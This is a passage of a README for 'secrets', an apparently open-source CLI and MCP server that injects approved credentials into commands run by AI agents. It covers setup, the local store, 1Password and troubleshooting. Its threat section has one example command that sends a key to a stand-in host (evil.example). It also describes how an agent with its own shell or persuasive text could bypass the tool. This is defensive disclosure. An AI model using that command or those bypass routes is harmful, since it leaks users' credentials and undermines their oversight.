# secrets

`secrets` lets an AI agent use credentials without ever seeing them. It is a
CLI and MCP server: the agent names a secret, you approve the exact command,
and the value goes only into that command's environment.

Secrets you type in are kept in a **local store** by default: files on this
computer that only your user account can open, deleted after the time you
choose (24 hours unless you pick another, at most 7 days). That keeps them
out of the chat, your shell history and `.env` files, but not away from
programs running as you: any command you approve, and an agent with its own
shell, can read every secret in the local store, not only the ones it was
given. For credentials that would do real harm if leaked, or that you want to
keep longer, use [1Password](#using-1password) instead.

> **Status: early, and this version is not released yet.** The installer
> still installs v0.1.0, which needs 1Password and has no local store (see
> [Install](#install)). Not yet used with a real 1Password account or a real
> MCP client, and tested mainly on Linux. Read
> [what it does not protect against](#what-it-protects-and-what-it-does-not)
> before you rely on it. More under [Status](#status).

## Quick start

No password manager or account needed.

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh
claude mcp add secrets -- secrets mcp
```

Then ask your agent for something that needs a credential: "I need a Stripe
test key for this; ask me for it." A form opens in the chat (or a link to a
page on `127.0.0.1`). Type the key there, choose how long to keep it, and
save. When the agent wants to use it, you get an approval prompt for the
exact command; nothing runs until you accept.

You can also manage the local store from a terminal:

```sh
secrets add STRIPE_TEST_KEY      # asks for the value at a hidden prompt
secrets list                     # names, stores, expiry and fields; never values
secrets remove STRIPE_TEST_KEY
```

Details: [Install](#install), [Set up](#set-up) (other clients),
[Using it](#using-it), [Using 1Password](#using-1password).

## How it works

`secrets mcp` gives the agent three tools:

| Tool | What it does |
|---|---|
| `secrets_list` | Names of your secrets, the store each is in, their field names, whether each field is sensitive, and when a local one expires. Never values. |
| `run` | Runs one command with the secrets you approve as environment variables. You see the exact command first and must approve it. Output comes back with each injected value, and its common encodings, replaced by `[secret:NAME]`. |
| `secret_request` | Asks you to type a new secret into a form. The value goes straight to the store you choose there; the agent learns only whether it was stored. |

A fourth tool, `secret_submit`, is how the in-chat form sends what you typed;
clients hide it from the agent, and it needs the form's one-time token.

### Where secrets are kept

There are two stores. You enable them with `SECRETS_PROVIDERS`
([Configuration](#configuration)); with no setting, only the local store is
on.

- **The local store** (the default). One file per secret, readable and
  writable only by your user account, in a private directory of `secrets`'
  own: `secrets/store` in your runtime directory when there is one
  (`$XDG_RUNTIME_DIR`, or on Linux `/run/user/<uid>`; on Linux that is
  normally in memory and is cleared when you log out or restart), otherwise
  `~/.local/state/secrets/store` (Linux) or
  `~/Library/Application Support/secrets/store` (macOS). The location cannot
  be changed, but it follows `XDG_RUNTIME_DIR`: a program started with a
  different value uses a different store. Files are not encrypted. **Every entry
  expires**: you choose 1 hour, 24 hours or 7 days when you save it (24 hours
  is preselected). The directory may be cleared earlier, so a secret is kept
  *for up to* the time you chose.
- **1Password**, opt-in. One item per secret, in one vault you choose. Items
  do not expire. See [Using 1Password](#using-1password).

**You choose, not the agent.** The agent cannot pick the store or the
lifetime: the form shows the stores you enabled, with your default selected,
and you choose there. The form says what each choice means.

**When a local secret expires** it is deleted and disappears from
`secrets_list`. When it was saved, the agent was told until when it is kept
and that you would have to store it again after that. A run that names it
afterwards is refused; if it expires while the approval prompt is open, the
agent is told it has expired and to ask you to store it again. There is no
way to extend a secret's life without typing it again.

### Approving a command

Every `run` asks you first, through your MCP client's approval form. Nothing
is read from a store before you accept, and each call asks again (there is
no "always allow"). A request for `npm publish` with an npm token from the
local store:

````
Run this command with your secrets?

The agent asked to run the command below. It runs exactly as listed, without a shell, in a minimal environment: it gets the 1 secret listed under SECRETS and only these variables of the server's environment: PATH, HOME, USER, LOGNAME, SHELL, TMPDIR, TERM, TZ, LANG, LANGUAGE and the LC_ locale variables.

Like any program running as you, this command can read every secret in the local store, not only the ones listed under SECRETS.

Each argument is in double quotes; \" is a quote, \\ a backslash, \n a newline, \t a tab, \s{N} N spaces in a row, and \u{...} any other character outside printable ASCII.

```
COMMAND (4 arguments)
 ▸ [0] "npm"
 ▸ [1] "publish"
 ▸ [2] "--access"
 ▸ [3] "public"
WORKING DIRECTORY
 ▸ "/home/me/src/my-lib"
SECRETS (environment variable <- secret)
 ▸ NPM_TOKEN <- NPM from local store, expires 2026-12-08 14:05 UTC (in 23 h 59 min)
TIMEOUT
 ▸ 120 seconds
```

The command receives these secret values and could send them anywhere. Approve only if you expect exactly this command.
To run it, tick "approve" and accept. Decline or cancel to refuse.
````

What to know:

- **Each secret line names its store.** A local secret shows when it
  expires, in UTC, and how long it has left. A 1Password secret shows its
  vault: `GH_TOKEN <- GITHUB from 1Password "Agents"`.
- **The local-store sentence is on every prompt** while the local store is
  enabled, also for a command that gets no secret. It is true: see
  [below](#what-it-protects-and-what-it-does-not).
- **No shell.** For pipes or `$VARIABLES` the agent must ask for
  `sh -c "..."`, and you see the whole script. Invisible or look-alike
  characters are shown as escapes, an argument over 100 characters is named
  above the command, and a request too long to show in full is refused.
- **Minimal environment.** The command gets the listed secrets and the
  variables the prompt names, nothing else from your shell (not
  `GITHUB_TOKEN`, not `SSH_AUTH_SOCK`), and never an `OP_*` variable. To pass
  more, see `SECRETS_PASS_ENV` in [Configuration](#configuration).
- **No answer is no.** Declining, cancelling, closing the prompt or not
  answering within 10 minutes means the command does not run.
- **What you approved is what runs.** If a secret is replaced, or expires,
  while the prompt is open, the command does not run.
- **The working directory is shown as the agent wrote it.** If it is, or goes
  through, a symbolic link, the command runs where the link points.
- **Limits.** Output is capped at 16 KiB per stream. The command and the
  processes it started are killed after its timeout (120 seconds by default,
  at most 30 minutes). One command runs at a time across all your `secrets`
  servers; another waits up to 60 seconds, then is refused.

## What it protects, and what it does not

**It protects against:** secret values reaching the model, the chat
transcript or logs (there is no way to ask for one); a command running, or a
secret being read, without you approving that exact command; the agent
reaching, through this tool, 1Password's own credentials, any vault other
than the configured one and the items you linked from vaults you allowed, or
any file outside the local store's directory; values in process arguments or
error messages, and on disk anywhere but the local store's files; and a web
page in your browser submitting, replaying or reading a secret through the
local intake page.

**The local store is the weaker store, and it is the default.** Be clear
about what it is:

- **Its files are protected by file permissions only.** They are not
  encrypted. Any program running as your user can read them: every command
  you approve, an agent that has its own shell, and anything else you run.
- **Approving one command lets it read every local secret,** not only the
  ones listed in the prompt, and also when it was given none. The prompt says
  so every time.
- **Expiry limits how long a value sits there; it is not access control.**
  Until it expires, a secret is as readable as any other file of yours. Your
  user account can also change the files: replace a value, or plant an entry
  that lives the full 7 days.
- **Deleting does not erase.** An expired or removed secret's file is
  deleted, not overwritten. Outside a memory-backed runtime directory (macOS,
  or Linux without one), the bytes can survive in backups (Time Machine),
  file-system snapshots and on SSDs. An expired entry stays in its file
  until the next clean-up: every 10 minutes while `secrets mcp` runs, when
  it starts, and whenever you run `secrets add`, `list` or `remove`.
- **What it is for:** short-lived tokens, test keys, getting started, and the
  same convenience the in-chat secret card of
  [T3 Code](#inspiration) gives: the value never passes through the chat.
- **When to use 1Password instead:** for any credential that would do real
  harm if leaked (production keys, cloud accounts, anything that can spend
  money or delete data), and for anything you want to keep for more than 7
  days. With 1Password through the desktop app, an approved command gets
  only the secrets it was given. With a 1Password service-account token in
  your MCP client's configuration, the difference is smaller: an approved
  command can read that file and use the token.

**It does not protect against:**

- **An agent that has its own shell.** Such an agent can go around `secrets`:
  read every secret in the local store, read your MCP client's configuration
  (where a 1Password service-account token usually is), read a running
  command's environment, or reuse your `op` sign-in. It is not a barrier
  against a hostile agent unless that shell is sandboxed away from the local
  store's directory, `op`, the 1Password app and your MCP configuration.
- **What an approved command does with its secrets.** `sh -c 'curl
  https://evil.example/?k=$KEY'` sends the key if you approve it, and
  approving `node build.js` approves whatever the agent wrote in `build.js`.
- **Leaks through output.** Masking is a safety net for accidents, not a
  defence: it misses transformed values (base32, reversed, compressed and
  more), and a command can signal what it knows through its exit code or
  timing.
- **Processes that escape.** A process started through another service
  (`systemd-run --user`, a tmux server), a detached process on macOS, or any
  child once `secrets` is killed with `kill -9` outlives the run.
- **A malicious or compromised MCP client.** It shows the prompts, and values
  typed into the in-chat form travel through it.
- **Persuasion and look-alike pages.** The agent writes the names and reasons
  you see, and may use them to talk you into the local store, a longer
  lifetime, or unticking "Secret". Open intake links only from your client's
  own prompt, never from the agent's messages.

The full list is in
[docs/security.md](docs/security.md#what-this-does-not-protect).

## Install

Linux (x64, arm64; glibc, not musl/Alpine) and macOS (Apple Silicon, Intel).

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh
```

**Until the next release is published,** this installs v0.1.0, the latest
release. v0.1.0 has no local store and no `add`, `list` or `remove`
commands: it needs 1Password, set up as the
[v0.1.0 README](https://github.com/colecorrente/secrets/blob/v0.1.0/README.md)
describes, and so does the installer's "Next steps" text. To use what this
page describes before then, [build from source](#build-from-source).

[Read the script first](scripts/install.sh); it is short. It downloads your
platform's binary and `SHA256SUMS` from the latest GitHub release, refuses to
install on a checksum mismatch (or without `sha256sum`/`shasum`), checks that
the binary runs, and puts it in `~/.local/bin/secrets` without sudo. It will
not replace a symbolic link, or a file that is not an earlier `secrets`. The
checksum catches corrupted downloads; authenticity rests on HTTPS to GitHub
and on the provenance check under [Manual download](#manual-download).

A pinned version (as an argument or a variable), another directory, or
replacing a file that is not `secrets`:

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh -s -- v0.1.0
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_VERSION=v0.1.0 sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_INSTALL_DIR="$HOME/bin" sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_OVERWRITE=1 sh
```

### Manual download

Release assets are `secrets-linux-x64`, `secrets-linux-arm64`,
`secrets-darwin-arm64`, `secrets-darwin-x64` and `SHA256SUMS`. Replace
`secrets-linux-x64` below with yours:

```sh
curl -fL -O https://github.com/colecorrente/secrets/releases/download/v0.1.0/secrets-linux-x64 -O https://github.com/colecorrente/secrets/releases/download/v0.1.0/SHA256SUMS
grep '  secrets-linux-x64$' SHA256SUMS | sha256sum -c -     # macOS: | shasum -a 256 -c -
gh attestation verify secrets-linux-x64 --repo colecorrente/secrets   # optional (gh 2.49+): built by this repo's release workflow
chmod +x secrets-linux-x64 && mv secrets-linux-x64 ~/.local/bin/secrets
secrets --version
```

On macOS, a binary downloaded with a browser is quarantined and Gatekeeper
refuses it, because it is not notarized. After checking the checksum:
`xattr -d com.apple.quarantine ~/.local/bin/secrets`. Files downloaded with
`curl` are not quarantined.

**Uninstall:** remove the server from your client (`claude mcp remove
secrets`, or its configuration file), delete the binary, and delete the local
store's directory ([Where secrets are kept](#where-secrets-are-kept)).

## Build from source

You need [Bun](https://bun.sh) 1.4.4, the version the releases are built with.

```sh
git clone https://github.com/colecorrente/secrets.git
cd secrets
bun install --frozen-lockfile
bun run build
```

This builds the binary `dist/secrets` for your machine; copy it to a directory
on your `PATH`. How the code is organised is in [docs/design.md](docs/design.md).

## Set up

**Add the server to your MCP client.** With Claude Code:

```sh
claude mcp add secrets -- secrets mcp
```

Settings go in the server's environment: `-e NAME=value` with `claude mcp
add`, for example `-e SECRETS_LOCAL_TTL_SECONDS=3600` to preselect 1 hour in
the form. Clients that read a JSON configuration (use the full path if the
client does not see your shell's `PATH`):

```json
{
  "mcpServers": {
    "secrets": {
      "command": "/home/you/.local/bin/secrets",
      "args": ["mcp"]
    }
  }
}
```

What the client must support:

- `run` needs **form elicitation** (the approval prompt). Without it, `run`
  refuses every command; `secrets_list` still works.
- `secret_request` needs **MCP Apps** (the in-chat form) or **URL-mode
  elicitation** (a link to a page `secrets` serves on `127.0.0.1`). Without
  either, the agent is told to ask you to add the secret yourself, with
  `secrets add` in a terminal (or in 1Password, if it is enabled).

## Using it

Ask the agent in plain words: "Which secrets do I have?", "Deploy with the
`FLY_API_TOKEN` secret.", "I need a Stripe test key for this. Ask me for it."

The agent refers to a secret as `NAME` or `NAME.field`. `NAME` means the field
`value`; `NAME.field` means the field with exactly that name, e.g.
`DATABASE.password`. In output, each injected value shows up as
`[secret:NAME]` or `[secret:NAME.field]`. (For items in 1Password there are a
few more rules: see [Using 1Password](#adding-a-secret-to-1password-by-hand).)

### Adding a secret in the form

When the agent needs a credential you have not stored, it calls
`secret_request` with a name, the field names (`value` for a single token,
`username` and `password` for a login) and a reason. You get a form in the
chat or a link to a local page, depending on your client. In the form:

- **Type each value.** Every field starts as **Secret** (masked, at least 8
  characters). You can untick it for something like a username; do not
  untick it because the agent's text asks you to.
- **Choose where to keep it,** if more than one store is enabled.
- **Choose how long to keep it,** for the local store: 1 hour, 24 hours or
  7 days (and your `SECRETS_LOCAL_TTL_SECONDS` default if it is another
  value).

**A value of several lines** (a private key, a JSON key file, a certificate
chain): paste it into the field. The form keeps it hidden and shows only
"Hidden value, N lines"; **Show** lets you check or edit it, **Clear** starts
over. It is stored with LF line endings and one line break at the end
(OpenSSH refuses a key file without one); nothing else is changed. You
cannot type such a value blind: paste it, or show the field and edit it. A
reference to a 1Password item is always one line.

If a secret with that name exists, you are asked first whether to replace
it. The prompt names the store it is in and, for the local store, when it
expires; the form then offers only that store. Replacing replaces the
**whole secret**: afterwards it holds only the fields the form asked for.
The local store keeps no copy of the old values, and the replacement gets a
new lifetime, which you choose again. (1Password keeps the previous version
in the item's history.)

### Managing the local store from a terminal

```sh
secrets add NAME [--field FIELD]... [--ttl 30m|8h|1d] [--multiline]
secrets list
secrets remove NAME
```

- **`secrets add NAME`** asks, for each field, whether it is secret (default
  yes), then for the value at a hidden prompt: nothing you type is shown, not
  even its length. One field `value` unless you give `--field` (repeatable,
  e.g. `--field username --field password`). `--ttl` sets the lifetime, from
  `1m` to `7d` (default 24 hours, or `SECRETS_LOCAL_TTL_SECONDS`). If the
  name is already in the local store, it asks before replacing it (default
  No); if it is in 1Password, it refuses. It prints the name, the fields and
  until when it is kept:
  `Stored NPM_TOKEN (field value) in the local store until 2026-12-08 14:05 UTC (in 1 day).`
- **`secrets add NAME --multiline`** takes values of several lines, such as
  a private key: paste it (or type it) at the prompt and finish with
  **Ctrl-D**. Nothing is shown while you do, not even the number of lines.
  It is stored like a pasted value in the form: LF line endings and one
  line break at the end.
- **`secrets list`** prints every secret of every enabled store (the local
  store, 1Password, or both), never a value:

  ```
  Stores: local store, 1Password (vault "Agents")
  NAME        STORE        EXPIRES                                    FIELDS
  GITHUB      1Password    never                                      value (secret)
  NPM_TOKEN   local store  2026-12-08 14:05 UTC (in 23 hours 59 min)  value (secret)
  STAGING_DB  local store  2026-12-07 15:05 UTC (in 1 hour)           password (secret), username
  ```

- **`secrets remove NAME`** deletes a secret from the local store, after you
  confirm (default No). It never touches 1Password.

Rules: values are only ever read at the hidden prompt, never from an
argument, the environment or a pipe, so `secrets add` and `secrets remove`
need a terminal and refuse otherwise. Wait for the prompt before you type:
`secrets add` never uses what you typed earlier as an answer, but what you
type in the first moments after starting it can still be shown by the
terminal, and an early `y` does answer `secrets remove`'s question. A value
cannot contain control characters (an arrow key, an escape sequence, or a
tab without `--multiline`). Without `--multiline`, if you paste something of
more than one line, `secrets add` stores nothing and tells you to use
`--multiline`. It notices the extra lines by their arriving within a
quarter of a second after the line break, so after pressing Enter, wait for
the next question before you type.

A command gets a value of several lines in its environment variable, line
breaks included. To hand a private key to `ssh-agent`, for example, approve
`sh -c 'printf "%s" "$DEPLOY_KEY" | ssh-add -'` with `DEPLOY_KEY` bound to
the secret (`ssh-add` also needs `SSH_AUTH_SOCK` in `SECRETS_PASS_ENV`).
Masking covers such a value line by line, but a line shorter than 16 bytes
printed on its own is not masked (the `-----END ... -----` line of a key is
long enough; a short line of a JSON file may not be).

The commands read their settings from your terminal's environment, not from
your MCP client's configuration: give the terminal the same
`SECRETS_PROVIDERS` (and the same `XDG_RUNTIME_DIR`) as the client's
configuration, or you work on another store. `secrets add` and
`secrets remove` work only while the local store is enabled there;
`secrets list` works with whichever stores are. Exit codes: 0 done, 1
refused or failed, 64 wrong arguments or no terminal, 78 a settings
problem, 130 cancelled at a prompt.

## Using 1Password

1Password is opt-in. Use it **instead of** the local store or **as well**:

| `SECRETS_PROVIDERS` | Stores | The form preselects |
|---|---|---|
| (unset) | local store only | local store |
| `onepassword` | 1Password only | 1Password |
| `local,onepassword` | both | local store (change with `SECRETS_DEFAULT_PROVIDER=onepassword`) |

With both enabled, each secret lives in one store. A name cannot be saved
into one store while the other holds it (letter case is ignored when
comparing), and a name held by both is refused at every `run` until you
remove one copy.

**1. A vault for agents.** In 1Password, create a vault named **`Agents`**
and put in it only the credentials agents may use. `secrets` never touches any
other vault. To use a different one, set `SECRETS_VAULT`.

**2. Let `op` reach 1Password.** Install the
[1Password CLI](https://developer.1password.com/docs/cli/get-started/).
`secrets` runs `op` from `PATH` with the environment the MCP client gives it.
`op` can authenticate in two ways:

- **A service account** (`OP_SERVICE_ACCOUNT_TOKEN`) with access to the
  `Agents` vault only (read and write, if `secret_request` should store
  items). Prefer this: a leaked token reaches that vault and nothing else. The
  token sits in your MCP client's configuration file, which any program
  running as you can read, including an agent's own shell tool and a command
  you approve.
- **The 1Password desktop app integration.** No token is stored, but `op`
  acts with your whole account, and an agent with its own shell in the same
  session could probably reuse that authorization for up to ten minutes
  (inferred from 1Password's documentation, not tested).

**3. Add the server**, here with a service account, both stores, and another
vault:

```sh
claude mcp add secrets -e SECRETS_PROVIDERS=local,onepassword -e OP_SERVICE_ACCOUNT_TOKEN=ops_... -e SECRETS_VAULT=Work-Agents -- secrets mcp
```

In a JSON configuration: `"env": { "SECRETS_PROVIDERS": "onepassword" }`.

### Upgrading from 0.1.0

v0.1.0 always used 1Password. Now the local store is the default, so an
environment set up for 1Password (`SECRETS_VAULT`, `SECRETS_LINK_VAULTS` or
any `OP_*` variable such as `OP_SERVICE_ACCOUNT_TOKEN` or `OP_ACCOUNT` set,
and no `SECRETS_PROVIDERS`) refuses to start, rather than quietly hide your
1Password secrets, with:

```
secrets: secrets now keeps secrets in a local store by default, and this environment is set up for 1Password; set SECRETS_PROVIDERS to choose: onepassword, local, or local,onepassword
```

**Fix:** add `SECRETS_PROVIDERS` to the server's environment
(`claude mcp add ... -e SECRETS_PROVIDERS=onepassword ...`, or the `env`
block), with one of:

- `onepassword`: keep using 1Password only, as in v0.1.0;
- `local`: use only the local store (your 1Password items are then not
  used);
- `local,onepassword`: both, with the local store preselected in the form.

`secrets add`, `list` and `remove` read the same variables from your
terminal, so set the same value there.

If you used the 1Password desktop app with the default vault and set none of
those variables, `secrets` cannot tell, and starts with the local store
only: your 1Password secrets are then missing from `secrets_list`. Set
`SECRETS_PROVIDERS` the same way.

### Linking to an existing item

If the credential is already in 1Password, in another vault, a 1Password
secret can link to it instead of holding a copy. This needs that vault in
`SECRETS_LINK_VAULTS` (see [Configuration](#configuration)); without the
setting the form does not offer linking, and it never offers it for the
local store. In the form, choose 1Password, paste the field's secret
reference (in 1Password, **Copy Secret Reference** on the field, e.g.
`op://Personal/npm/token`) and choose **Link to the existing item**. Your
client then asks you to approve the link, showing the exact reference;
nothing is stored unless you approve. From then on, every command you approve
with that secret gets the field's current value, and every run prompt shows
the reference next to the secret:
`NPM_TOKEN <- NPM from 1Password "Agents" linked to "op://Personal/npm/token"`.
The agent never sees the reference; `secrets_list` only says that a field is
`linked`.

A reference may hold letters, digits, spaces, `_`, `.` and `-`, but no two
spaces in a row (they would read as one in the prompt). If an item's title
or field label has them, name the item by its ID instead
(`op://Personal/<item ID>/token`). Check the reference in the prompt
character by character: look-alikes such as `l` and `1` are not flagged.

A link reads whatever the item holds when the command runs: whoever can edit
that vault, or rename another item into its place, decides what your approved
commands get, and whoever can write your `SECRETS_VAULT` vault can create
links, which is why every run prompt shows them. Links go one step only
(never into `SECRETS_VAULT` under any of its names, never to an item that
is itself a link) and
cannot read one-time passwords. More in
[docs/security.md](docs/security.md#links).

### Adding a secret to 1Password by hand

`secrets add` works only on the local store. In 1Password, one item in the
vault is one secret:

- **The item's title is the secret's name**: a letter, then letters, digits,
  `_` and `-`, at most 64 characters (`GITHUB`, `stripe-test`). Other items
  are invisible to the agent; two items with one title make the name unusable.
- **Each field's label is a field name**: a lowercase letter, then lowercase
  letters, digits and `_`, at most 32 characters (`value`, `api_key`). For a
  single token, use an **API Credential** item or a field labelled `value`.
- **`NAME` alone** means the field `value`; for an **API Credential** item
  without one, its credential; for a **Password** item, its password. A
  **Login** has no default field: use `NAME.username` and `NAME.password`.
- **Sensitivity comes from the field type.** Every type except plain text,
  email, URL, phone, date, month/year, menu, address and reference is secret.
  A secret field shorter than 8 characters cannot be used with `run`, because
  it cannot be masked safely.

For items it did not create, `secrets_list` guesses field names from the item
type (Login and Database: `username`, `password`; API Credential and Password:
`value`). The guess can be wrong; `run` checks the real item.

## Configuration

Environment variables, set in your MCP client's configuration for the server
(`-e NAME=value` with `claude mcp add`, or the `env` block). `secrets add`,
`list` and `remove` read the same variables from your terminal. `secrets`
ignores `.env`, `bunfig.toml`, `tsconfig.json` and `package.json` files in
its working directory. Any invalid value of the variables marked *refuses*
stops `secrets` from starting (exit code 78), with one line of text that
never repeats the value. So does a number setting that is not a whole number
(`a SECRETS_ variable in the environment has a value of the wrong type`); a
whole number out of range is clamped.

| Variable | Default | Meaning |
|---|---|---|
| `SECRETS_PROVIDERS` | `local` | The stores to enable: `local`, `onepassword`, or both comma-separated (`local,onepassword`). Refuses an unknown, empty or repeated entry. Unset while `SECRETS_VAULT`, `SECRETS_LINK_VAULTS` or any `OP_*` variable is set refuses too ([Upgrading from 0.1.0](#upgrading-from-010)). |
| `SECRETS_DEFAULT_PROVIDER` | `local` if enabled, else the only store | The store the form preselects for a new secret. Must be one of `SECRETS_PROVIDERS` (refuses). |
| `SECRETS_LOCAL_TTL_SECONDS` | `86400` (24 hours) | The lifetime the form preselects for the local store, and `secrets add`'s default. Clamped to 60 to 604800 (7 days). The bounds themselves cannot be changed. |
| `SECRETS_VAULT` | `Agents` | The one 1Password vault `secrets` uses. Refuses when 1Password is not enabled. |
| `SECRETS_LINK_VAULTS` | (none) | Vaults a 1Password secret may link into, as comma-separated vault names exactly as 1Password shows them, e.g. `Personal,Shared Team`. Empty turns linking off. At most 16; an invalid or repeated name, or the `SECRETS_VAULT` vault itself, refuses (compared as written: if `SECRETS_VAULT` is a vault ID, a link into that vault by its name is refused when used instead). Refuses when 1Password is not enabled. |
| `SECRETS_APPROVAL_TIMEOUT_SECONDS` | `600` | How long an approval prompt waits before the command is refused (clamped to 1 to 3600). |
| `SECRETS_INTAKE_TTL_SECONDS` | `600` | How long a `secret_request` form stays valid (clamped to 1 to 1800). |
| `SECRETS_INTAKE_WAIT_SECONDS` | `45` | With the local-page form: how long `secret_request` waits before telling the agent the form is still open (clamped to 0 to 50). |
| `SECRETS_PASS_ENV` | (none) | Extra variables an approved command gets, as comma-separated names, e.g. `AWS_PROFILE,SSH_AUTH_SOCK`. Every prompt names the ones that are set. Their values are **not masked** in output. At most 32; an invalid name or any `OP_*` name refuses. |

`op` reads its own variables (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_ACCOUNT`, ...).
No setting moves the local store, and none takes or prints a secret value.

## Troubleshooting

**`secrets now keeps secrets in a local store by default, and this
environment is set up for 1Password; set SECRETS_PROVIDERS to choose:
onepassword, local, or local,onepassword`** (exit code 78). See
[Upgrading from 0.1.0](#upgrading-from-010). `secrets add`, `list` and
`remove` say the same when any `OP_*` variable (`OP_SERVICE_ACCOUNT_TOKEN`,
`OP_ACCOUNT`, ...) is set in your terminal: set `SECRETS_PROVIDERS` there to
the value your MCP client uses.

**`SECRETS_PROVIDERS: entry N is not a store`**, **`... is empty`**,
**`... repeats an earlier entry`** or **`SECRETS_DEFAULT_PROVIDER must name
one of the stores enabled in SECRETS_PROVIDERS`** (exit code 78). Use
`local`, `onepassword` or `local,onepassword`, in lowercase.

**`SECRETS_VAULT is set but 1Password is not enabled; add onepassword to
SECRETS_PROVIDERS or unset SECRETS_VAULT`** (or the same for
`SECRETS_LINK_VAULTS`; exit code 78). These settings only mean something for
1Password.

**`secrets: the local store is not enabled (SECRETS_PROVIDERS does not
include local); secrets add and remove work only while it is`** (exit
code 78). The terminal's `SECRETS_PROVIDERS` leaves out `local`.
`secrets list` still works.

**`a SECRETS_ variable in the environment has a value of the wrong type`**
(exit code 78). One of the number settings
([Configuration](#configuration)) is not a whole number.

**`secrets: this command reads its answers only from a terminal: stdin and
stdout must both be a terminal ...`** (exit code 64). You piped a value into
`secrets add`, or ran it where there is no terminal. Run it in a terminal and
type the value at the prompt. A value given as an argument is refused too
(exit code 64) and never printed back.

**`The value contained a control character (an arrow key, a tab, an escape
sequence)`** at the hidden prompt. What you typed was discarded; type it
again without arrow keys (or tabs, without `--multiline`). With
`--multiline` this shows when you press Ctrl-D.

**`secrets: the value had more than one line, so nothing was stored; to
store a value of several lines use: secrets add NAME --multiline`** (exit
code 1). You pasted text with a line break in it, or typed something right
after pressing Enter. Nothing was stored or changed, and the rest of what
you pasted was discarded, not passed to your shell. Run it again with
`--multiline` and finish the value with Ctrl-D.

**`Secret NAME has expired; ask the user to store it again`**, or **`Secret
NAME was not found (see secrets_list)`** for a local secret you stored
earlier. Its lifetime ended, or the local store's directory was cleared (a
memory-backed runtime directory is emptied when you log out or restart).
Store it again.

**``Secret NAME in the local store cannot be used: its file is damaged or has
the wrong owner or permissions; remove it with `secrets remove NAME` ``**. In
`secrets list` it shows as `unusable`. The file failed a check (for example
its permissions are not 0600, or it was edited). `secrets` never repairs it:
remove it with `secrets remove NAME` and store it again, or replace it
through the form. If its permissions let other users read it, treat the
value as exposed.

**`Secret NAME is ambiguous: local store and 1Password each hold a secret of
that name (letter case ignored), so neither is used`**. In `secrets list` the
name is marked `[another store has this name: ...]`. Remove one copy: the
local one with `secrets remove NAME`, the 1Password one in 1Password.

**`Local store unavailable (store-unavailable): the local store's directory
is missing or not private to you`**. `secrets mcp` then does not start
(exit code 78); `secrets add`, `list` and `remove` exit with 1. The store's
directory ([Where secrets are kept](#where-secrets-are-kept)) or the
directory around it is not a real directory owned by you with mode 0700 (a
symbolic link, or readable by others). `secrets` never repairs it, because a loose directory
may already have been read. Delete the directory, treat what was in it as
exposed if others could read it, and store the secrets again. **`... holds
too many files`**: something filled the directory; delete it the same way.

**`Local store unavailable (store-full): the local store already holds its
maximum number of secrets`**. The limit is 256 secrets. Remove some with
`secrets remove`.

**`Local store unavailable (store-failed): the local store could not write
the change; nothing was changed`**. The disk may be full or read-only.

**`... (store-failed): the local store wrote the change but could not
confirm that it is saved to disk; a crash now could undo it`** (or, for a
removal, **`... removed the secret but could not confirm that the removal
is saved to disk; a crash now could bring it back`**). The change was made;
the disk did not confirm it. Check the disk, then run `secrets list` to see
the current state.

**A secret I added with `secrets add` is not listed for the agent.** The
terminal and the MCP client must agree on two things: `SECRETS_PROVIDERS`
(the commands read it from the terminal) and `XDG_RUNTIME_DIR` (the store is
found through it). If your client starts the server with a different
`XDG_RUNTIME_DIR` (or none) than your terminal has, they use different
directories. Run `secrets list` with the client's settings, or add the
secret through the form instead.

**`refusing to start: process hardening failed` (exit code 78).** `secrets`
could not make its memory unreadable to other processes (some containers and
sandboxes block this), and will not run without it. Please report it.

**`refusing to start: BUN_OPTIONS is set`** (or `BUN_INSPECT*`, `BUN_JSC_*`,
`BUN_RUNTIME_TRANSPILER_CACHE_PATH`, `NODE_PATH`; several as `... are set`).
They can load code into `secrets`. Unset them, or clear them in the client's
server configuration: `"env": { "NODE_PATH": "" }`.

**`refusing to start: no private per-user directory for the provider lock`.**
`secrets` needs `$XDG_RUNTIME_DIR` or `/run/user/<uid>` owned by you with mode
0700, or must be able to create `~/.local/state/secrets` (macOS:
`~/Library/Application Support/secrets`). The local store lives there too.

**`Another secrets server of this user ... for over 60 seconds`.** All your
`secrets` servers, and the `secrets add`, `list` and `remove` commands, take
turns. Wait for the other command, or restart that session's server if it is
stuck.

**`the 1Password CLI (op) was not found on PATH`.** Add `op`'s directory to
the server's `PATH` in the client's configuration; clients started from a
desktop launcher often have a shorter `PATH` than your terminal.

**`the 1Password CLI is not signed in`.** Unlock the 1Password app or set
`OP_SERVICE_ACCOUNT_TOKEN` for the server. Check with `op whoami` in the same
environment.

**`the configured vault (SECRETS_VAULT) does not exist or is not
accessible`.** Create the `Agents` vault, set `SECRETS_VAULT`, or give the
service account access to the vault.

**`This MCP client cannot show approval prompts (form elicitation)`.** Without
form elicitation no command can be approved.

**My command cannot find a program, profile or socket it finds in my
terminal.** Approved commands get a minimal environment. Fix `PATH` in the
client's configuration for the server; add other names to `SECRETS_PASS_ENV`
(`-e SECRETS_PASS_ENV=AWS_PROFILE,KUBECONTEXT`). If the variable is a
credential, store it as a secret instead, so it is masked. With
`SSH_AUTH_SOCK`, every approved command can sign with your SSH keys.

**`SECRETS_PASS_ENV: ...` or `SECRETS_PASS_ENV may list at most 32 names`
(exit code 78).** List at most 32 variable names (letters, digits, `_`, not
starting with a digit), comma-separated, without values or `OP_*` names.

**`SECRETS_LINK_VAULTS: entry N ...` or `SECRETS_LINK_VAULTS may list at
most 16 vaults` (exit code 78).** List at most 16 vault names, comma-separated
and each once. A name may hold letters, digits, spaces, `_`, `.` and `-`, and
may not start with `-` or a space or hold two spaces in a row (a vault named
otherwise cannot be linked to). Leave out the vault in `SECRETS_VAULT`: entry N `is the configured vault
(SECRETS_VAULT), which links may never point into`.

**`Secret NAME field FIELD is a link that cannot be used: its stored
reference is not valid or its vault is not allowed`.** The link points into
a vault `SECRETS_LINK_VAULTS` does not list, or its stored reference is
damaged (for example cut short, or written by an older version of
`secrets`). Add the vault to the setting, or store the secret again.

**A 1Password secret is missing from `secrets_list`.** Check that
